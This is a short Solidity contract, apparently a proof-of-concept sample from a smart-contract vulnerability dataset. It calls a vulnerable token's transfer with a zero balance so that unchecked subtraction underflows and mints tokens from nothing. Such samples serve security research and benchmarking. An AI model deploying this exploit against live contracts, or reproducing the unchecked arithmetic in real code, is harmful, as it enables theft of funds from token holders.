pragma solidity ^0.4.24;
import "../dataset/arithmetic/token.sol";

contract TokenAttack {
  Token public token;

  constructor(address _token) public {
    token = Token(_token);
  }

  // The attacker starts with a zero token balance. Because the vulnerable
  // transfer uses unchecked subtraction on an unsigned integer, sending any
  // positive amount underflows the attacker's balance to ~2^256, minting
  // tokens out of thin air.
  function attack(address _to, uint _value) public {
    token.transfer(_to, _value);
  }

  function myBalance() public view returns (uint) {
    return token.balanceOf(address(this));
  }
}
